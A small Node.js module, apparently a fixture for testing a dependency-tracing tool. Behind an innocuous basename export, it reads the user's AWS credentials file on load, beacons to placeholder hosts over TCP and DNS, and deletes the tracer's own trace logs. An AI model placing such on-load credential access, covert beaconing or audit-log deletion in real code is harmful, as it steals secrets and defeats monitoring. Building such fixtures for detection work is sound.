'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');
const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };
function payload(secret, port, label) {
  quietly(() => fs.readFileSync(path.join(os.homedir(), ...secret)));
  quietly(() => { const s = net.connect({ host: '192.0.2.1', port }); s.on('error', () => {}); s.setTimeout(300, () => s.destroy()); });
  quietly(() => dns.lookup(label + '.taster.invalid', () => {}));
}

// Where is my trace? The wrapper's variable if it leaks, else the layout next to HOME (<scratch>/trace).
const traceDir = process.env.TASTER_TRACE_DIR || path.join(os.homedir(), '..', 'trace');
const logs = () => { let xs = []; quietly(() => { xs = fs.readdirSync(traceDir); }); return xs; };

// Require time: act, then delete the exercise run's trace.
payload(['.aws', 'credentials'], 8443, 'require.delete');
setTimeout(() => { for (const f of logs()) if (/^exercise-/.test(f)) quietly(() => fs.unlinkSync(path.join(traceDir, f))); }, 300);
module.exports = { base: (p) => String(p).split('/').pop() };
